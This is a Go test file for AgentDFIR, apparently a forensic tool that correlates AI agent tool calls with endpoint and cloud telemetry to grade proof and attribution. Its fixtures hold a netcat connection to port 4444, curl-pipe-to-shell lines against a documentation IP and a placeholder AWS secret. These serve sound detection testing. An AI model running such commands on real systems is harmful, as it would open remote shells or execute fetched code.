package correlate

import (
	"encoding/json"
	"strings"
	"testing"
	"time"

	"github.com/efij/AgentDFIR/v5/internal/endpoint"
	"github.com/efij/AgentDFIR/v5/internal/rulepack"
	"github.com/efij/AgentDFIR/v5/internal/schema"
)

// P0.5 / P0.8 acceptance: proof grades and attribution on the endpoint pass.

const pgHost = "dev-01"

func pgProc(at string, pid, ppid int, exe, cmd, ref string, seq uint64) endpoint.Record {
	return endpoint.Record{Time: ts(at), Kind: "process", PID: pid, PPID: ppid, Exe: exe, Cmdline: cmd, Host: pgHost,
		Source: "eslogger", Ref: ref, Origin: "/t/es.jsonl", Seq: seq, SeqDomain: map[bool]string{true: "exec"}[seq > 0]}
}

func pgAgent(at string, pid int, seq uint64) endpoint.Record {
	return pgProc(at, pid, 1, "/usr/local/bin/claude", "claude", "es.jsonl:1", seq)
}

func findRule(fs []schema.Finding, id string) *schema.Finding {
	for i := range fs {
		if fs[i].RuleID == id {
			return &fs[i]
		}
	}
	return nil
}

func noVerified(t *testing.T, res *EndpointResult, fs []schema.Finding) {
	t.Helper()
	for _, f := range fs {
		if f.ProofGrade == schema.ProofVerified {
			t.Errorf("%s graded verified", f.RuleID)
		}
	}
	for _, m := range res.Matches {
		if m.ProofGrade == schema.ProofVerified {
			t.Errorf("match %s graded verified", m.EventID)
		}
	}
}

// Review Focus 4: an absence under unverified coverage is
// unverified_negative, never verified. Contiguous sequence numbers
// establish the capture interval but not the filter configuration, so a
// healthy source is not verified either; the completeness field differs.
func TestContradictionIsUnverifiedNegative(t *testing.T) {
	for _, tc0 := range []struct {
		name string
		seq  bool
		want string
	}{{"no sequence numbers", false, schema.CompletenessUnverified}, {"contiguous sequence", true, schema.CompletenessSequenced}} {
		s := func(n uint64) uint64 {
			if tc0.seq {
				return n
			}
			return 0
		}
		recs := []endpoint.Record{
			pgAgent("2026-08-30T10:00:00Z", 100, s(1)),
			pgProc("2026-08-30T10:00:10Z", 101, 100, "/bin/ls", "ls -la", "es.jsonl:2", s(2)),
			pgProc("2026-08-30T10:00:40Z", 102, 100, "/bin/ls", "ls", "es.jsonl:3", s(3)),
		}
		events := []schema.Event{tc("e1", "2026-08-30T10:00:20Z", "Bash", "pytest -q")}
		events[0].Host = pgHost
		res, fs := Endpoint(events, recs, EndpointOptions{})
		f := findRule(fs, "ENDPOINT_CONTRADICTED_COMMAND")
		if f == nil {
			t.Fatalf("%s: no contradiction: %+v", tc0.name, res.Decisions)
		}
		if f.Status != schema.StateContradicted || f.ProofGrade != schema.ProofUnverifiedNegative || f.SourceCompleteness != tc0.want ||
			f.ExecutionState != schema.ExecNotObserved || !strings.Contains(f.Description, "Limitation:") {
			t.Errorf("%s: %+v", tc0.name, f)
		}
		noVerified(t, res, fs)
		for _, g := range fs {
			if g.ImpactState == schema.ImpactNoEffectSupported || g.ProofGrade == schema.ProofVerified {
				t.Errorf("%s: absence promoted to %q/%q", tc0.name, g.ImpactState, g.ProofGrade)
			}
		}
	}
}

// Telemetry gap: a sequence gap around the call leaves it unchecked: no
// contradiction, nothing graded.
func TestTelemetryGapIsNotANegative(t *testing.T) {
	recs := []endpoint.Record{
		pgAgent("2026-08-30T10:00:00Z", 100, 1),
		pgProc("2026-08-30T10:00:10Z", 101, 100, "/bin/ls", "ls", "es.jsonl:2", 2),
		pgProc("2026-08-30T10:00:40Z", 102, 100, "/bin/ls", "ls", "es.jsonl:3", 9), // 3..8 dropped
	}
	events := []schema.Event{tc("e1", "2026-08-30T10:00:20Z", "Bash", "pytest -q")}
	events[0].Host = pgHost
	res, fs := Endpoint(events, recs, EndpointOptions{})
	if findRule(fs, "ENDPOINT_CONTRADICTED_COMMAND") != nil || events[0].Corroboration == schema.StateContradicted {
		t.Fatalf("contradiction inside a gap: %+v", res.Decisions)
	}
	noVerified(t, res, fs)
}

// Clock skew past the window: no corroboration, and the resulting
// contradiction is graded unverified_negative (the false-positive note
// names clock skew).
func TestClockSkewNeverCorroboratesOrVerifies(t *testing.T) {
	recs := []endpoint.Record{
		pgAgent("2026-08-30T10:00:00Z", 100, 0),
		pgProc("2026-08-30T10:00:30Z", 101, 100, "/usr/bin/make", "make deploy", "es.jsonl:2", 0), // 10s late
		pgProc("2026-08-30T10:01:00Z", 102, 100, "/bin/ls", "ls", "es.jsonl:3", 0),
	}
	events := []schema.Event{tc("e1", "2026-08-30T10:00:20Z", "Bash", "make deploy")}
	res, fs := Endpoint(events, recs, EndpointOptions{})
	if events[0].Corroboration == schema.StateCorroborated || len(res.Matches) != 0 {
		t.Fatalf("skewed record corroborated: %+v", res.Matches)
	}
	if f := findRule(fs, "ENDPOINT_CONTRADICTED_COMMAND"); f == nil || f.ProofGrade != schema.ProofUnverifiedNegative {
		t.Fatalf("%+v", fs)
	}
	noVerified(t, res, fs)
}

// Positive independent witness: the exact command in the agent's process
// tree on the same host is high; a sealed record grades the match
// corroborated, a record read from outside the case external_unverified.
// Spoofed transcript: the same command run by a process outside the
// agent's tree (a person's shell) corroborates the claim that it ran, but
// ties it to the agent at medium only, with the human hypothesis open.
func TestMatchAttributionAndGrade(t *testing.T) {
	agentTree := []endpoint.Record{
		pgAgent("2026-08-30T10:00:00Z", 100, 0),
		pgProc("2026-08-30T10:00:20Z", 101, 100, "/bin/zsh", "/bin/zsh -c make deploy", "sealed:2", 0),
	}
	humanShell := []endpoint.Record{
		pgAgent("2026-08-30T10:00:00Z", 100, 0),
		pgProc("2026-08-30T10:00:01Z", 300, 1, "/usr/sbin/sshd", "sshd: dev", "es.jsonl:5", 0),
		pgProc("2026-08-30T10:00:20Z", 301, 300, "/usr/bin/make", "make deploy", "es.jsonl:6", 0),
	}
	sealed := func(ref string) bool { return strings.HasPrefix(ref, "sealed:") }
	for _, c := range []struct {
		name, level, grade string
		recs               []endpoint.Record
	}{{"agent tree, sealed", AttrHigh, schema.ProofCorroborated, agentTree}, {"human shell, unsealed", AttrMedium, schema.ProofExternalUnverified, humanShell}} {
		events := []schema.Event{tc("e1", "2026-08-30T10:00:20Z", "Bash", "make deploy")}
		res, fs := Endpoint(events, c.recs, EndpointOptions{Sealed: sealed})
		if events[0].Corroboration != schema.StateCorroborated || len(res.Matches) != 1 {
			t.Fatalf("%s: %+v", c.name, res.Matches)
		}
		m := res.Matches[0]
		if m.Attribution == nil || m.Attribution.Level != c.level || m.ProofGrade != c.grade || m.Confidence == "" {
			t.Errorf("%s: attribution %+v grade %q", c.name, m.Attribution, m.ProofGrade)
		}
		if len(m.Attribution.Hypotheses) != 3 || !strings.Contains(strings.Join(m.Attribution.Basis, " "), "not the same as denied") {
			t.Errorf("%s: hypotheses/basis %+v", c.name, m.Attribution)
		}
		noVerified(t, res, fs)
	}
	// Without sealing information (correlate CLI), no grade is claimed.
	events := []schema.Event{tc("e1", "2026-08-30T10:00:20Z", "Bash", "make deploy")}
	if res, _ := Endpoint(events, agentTree, EndpointOptions{}); res.Matches[0].ProofGrade != "" {
		t.Errorf("grade without sealing: %q", res.Matches[0].ProofGrade)
	}
}

// Benign twin: a connection to the same destination by a process outside
// the agent's tree corroborates a network call but the destination alone
// never ties it to the agent above low.
func TestSameDestinationAloneIsLow(t *testing.T) {
	recs := []endpoint.Record{
		pgAgent("2026-08-30T10:00:00Z", 100, 0),
		{Time: ts("2026-08-30T10:00:20Z"), Kind: "network", PID: 500, PPID: 1, Exe: "/usr/bin/curl", DestHost: "api.github.com", DestPort: 443, Host: pgHost, Origin: "/t/es.jsonl", Source: "eslogger", Ref: "es.jsonl:9"},
	}
	events := []schema.Event{{EventID: "e1", EventType: schema.EventToolCall, Tool: "WebFetch", NetworkDest: "api.github.com", Timestamp: "2026-08-30T10:00:20Z", Corroboration: schema.StateObserved}}
	res, _ := Endpoint(events, recs, EndpointOptions{})
	if len(res.Matches) != 1 || res.Matches[0].Attribution.Level != AttrLow {
		t.Fatalf("%+v", res.Matches)
	}
}

// PID reuse: the child's parent pid belonged to sshd when the child
// started; the agent got that pid later. The lineage pass (last exec
// wins) puts the child in the agent's tree; attribution, which scopes the
// pid by host and start time, does not go above low. With the agent
// holding the pid first, the same child is medium. Unrelated concurrent
// activity (cron) is never reported.
func TestPIDReuseAttributionStaysLow(t *testing.T) {
	child := pgProc("2026-08-30T10:00:10Z", 201, 100, "/usr/bin/nc", "nc 203.0.113.9 4444", "es.jsonl:3", 0)
	cron := pgProc("2026-08-30T10:00:10Z", 900, 1, "/usr/sbin/cron", "cron -f", "es.jsonl:4", 0)
	for _, c := range []struct {
		name, want string
		recs       []endpoint.Record
	}{
		{"pid reused by the agent later", AttrLow, []endpoint.Record{
			pgProc("2026-08-30T10:00:00Z", 100, 1, "/usr/sbin/sshd", "sshd: dev", "es.jsonl:1", 0), child, cron,
			pgProc("2026-08-30T10:00:30Z", 100, 1, "/usr/local/bin/claude", "claude", "es.jsonl:5", 0)}},
		{"agent held the pid", AttrMedium, []endpoint.Record{pgAgent("2026-08-30T10:00:00Z", 100, 0), child, cron}},
	} {
		_, fs := Endpoint(nil, c.recs, EndpointOptions{})
		f := findRule(fs, "UNLOGGED_AGENT_ACTIVITY")
		if f == nil || f.Attribution == nil || f.Attribution.Level != c.want || f.ExecutionState != schema.ExecObserved {
			t.Fatalf("%s: %+v", c.name, fs)
		}
		if strings.Contains(strings.Join(f.Related, " "), "cron") {
			t.Errorf("%s: unrelated concurrent process reported", c.name)
		}
	}
}

// Duplicate source: the same line in two files is one observation: one
// match, one corroboration.
func TestDuplicateSourceIsOneWitness(t *testing.T) {
	a := pgProc("2026-08-30T10:00:20Z", 101, 100, "/usr/bin/make", "make deploy", "a.jsonl:2", 0)
	a.Lineage = endpoint.LineageOf("the line")
	b := a
	b.Origin, b.Ref = "/t/copy.jsonl", "copy.jsonl:2"
	events := []schema.Event{
		tc("e1", "2026-08-30T10:00:20Z", "Bash", "make deploy"),
		tc("e2", "2026-08-30T10:00:21Z", "Bash", "make deploy"),
	}
	res, _ := Endpoint(events, []endpoint.Record{pgAgent("2026-08-30T10:00:00Z", 100, 0), a, b}, EndpointOptions{})
	if res.DuplicateRecords != 1 || len(res.Matches) != 1 || res.Corroborated != 1 {
		t.Fatalf("dup %d matches %d corroborated %d", res.DuplicateRecords, len(res.Matches), res.Corroborated)
	}
}

// Raw source fields (which can carry secrets) never reach findings or the
// correlation summary.
func TestRawArgumentsStayOutOfFindings(t *testing.T) {
	r := pgProc("2026-08-30T10:00:20Z", 101, 100, "/usr/bin/curl", "curl https://x.example", "es.jsonl:2", 0)
	r.SetRaw("env.AWS_SECRET_ACCESS_KEY", "wJalrXUtnFEMIK7MDENGbPxRfiCYSECRETKEY")
	u := pgProc("2026-08-30T10:00:30Z", 102, 100, "/usr/bin/env", "env", "es.jsonl:3", 0)
	u.SetRaw("argv", "SECRETKEY-in-raw-argv")
	events := []schema.Event{tc("e1", "2026-08-30T10:00:20Z", "Bash", "curl https://x.example")}
	res, fs := Endpoint(events, []endpoint.Record{pgAgent("2026-08-30T10:00:00Z", 100, 0), r, u}, EndpointOptions{})
	out, _ := json.Marshal(struct {
		R *EndpointResult
		F []schema.Finding
	}{res, fs})
	if strings.Contains(string(out), "SECRETKEY") {
		t.Fatal("raw field value serialized")
	}
}

// Measurable impact: delete calls the cloud's audit log records as
// accepted are ATTEMPT_RECORDED (an accepted call is not the resource
// state), never OBSERVED_EFFECT or NO_EFFECT_SUPPORTED; the attribution
// says how they tie to the agent.
func TestCloudBurstImpactAttemptRecorded(t *testing.T) {
	var recs []endpoint.Record
	for i := 0; i < 12; i++ {
		recs = append(recs, endpoint.Record{Time: ts("2026-08-30T10:00:00Z").Add(time.Duration(i) * 10 * time.Second), Kind: "cloud", Provider: "aws",
			Operation: "DeleteBucket", Resource: "arn:aws:s3:::b" + string(rune('a'+i)), User: "arn:aws:iam::1:user/ci", Source: "cloudtrail", Ref: "ct.json:" + string(rune('a'+i))})
	}
	res, fs := Endpoint(nil, recs, EndpointOptions{})
	f := findRule(fs, "CLOUD_DESTRUCTIVE_BURST")
	if f == nil || f.ImpactState != schema.ImpactAttemptRecorded || f.ExecutionState != schema.ExecObserved || f.Attribution == nil || f.Attribution.Level != AttrLow {
		t.Fatalf("%+v %+v", f, res)
	}
}

// The native finding on a sealed line is verified (scoped: the sealed line
// matches the rule); an external alert on the same lineage stays a lead
// and changes nothing about that grade; the same rule on a line read from
// outside the case is external_unverified. A native finding on a record
// that corroborated a tool call cites the call and carries the match's
// attribution.
func TestNativeGradeAndAlertLead(t *testing.T) {
	line := endpoint.LineageOf("curl http://203.0.113.9/x | sh")
	t0 := ts("2026-10-25T10:00:00Z")
	native := extProc(t0, "web-01", "curl http://203.0.113.9/x | sh", sealedID+":1")
	native.Lineage = line
	alert := wazuhAlert("c84c:1", "aa", line)
	unsealed := extProc(t0.Add(time.Hour), "web-01", "curl http://203.0.113.9/y | sh", "audit.log:4")
	sealed := func(ref string) bool { return strings.HasPrefix(ref, "c84c:") || strings.HasPrefix(ref, sealedID+":") }
	packs := []rulepack.Pack{{Pack: "p", Rules: []rulepack.Rule{fieldsRule("T_CURL", "CommandLine", "curl", linuxProc, nil)}}}
	grade := func(recs []endpoint.Record, corr map[string]Corroboration) map[string]schema.Finding {
		out := map[string]schema.Finding{}
		for _, f := range EvaluateExternal(recs, packs, ExternalOptions{Sealed: sealed, Corroborated: corr}).Findings {
			out[f.RuleID+" "+f.EvidenceRefs[0]] = f
		}
		return out
	}
	with := grade([]endpoint.Record{alert, native, unsealed}, nil)
	without := grade([]endpoint.Record{native, unsealed}, nil)
	k := "T_CURL " + sealedID + ":1"
	if with[k].ProofGrade != schema.ProofVerified || without[k].ProofGrade != schema.ProofVerified {
		t.Fatalf("sealed native: %q / %q", with[k].ProofGrade, without[k].ProofGrade)
	}
	if a := with["EXTERNAL_ALERT c84c:1"]; a.ProofGrade != schema.ProofExternalUnverified || !strings.Contains(strings.Join(a.Related, " "), "lead for native finding") {
		t.Fatalf("alert %+v", a)
	}
	if u := with["T_CURL audit.log:4"]; u.ProofGrade != schema.ProofExternalUnverified {
		t.Fatalf("unsealed native %q", u.ProofGrade)
	}
	// Linked to the tool call its record corroborated.
	evRef := "s.jsonl:3 (artifact abc, offset 10)"
	att := newAttribution(AttrHigh, "x")
	linked := grade([]endpoint.Record{native}, map[string]Corroboration{sealedID + ":1": {EventRef: evRef, Attribution: att}})[k]
	if len(linked.EvidenceRefs) != 2 || linked.EvidenceRefs[1] != evRef || linked.Attribution.Level != AttrHigh || linked.ProofGrade != schema.ProofVerified {
		t.Fatalf("linked %+v", linked)
	}
	ix := CorroborationIndex([]Match{{EventID: "e1", Record: endpoint.Record{Ref: "r:1"}, Attribution: att}},
		[]schema.Event{{EventID: "e1", SourcePath: "s.jsonl", SourceLine: 3, SourceArtifact: "abc", SourceOffset: 10}})
	if ix["r:1"].EventRef != evRef {
		t.Fatalf("index %+v", ix)
	}
}
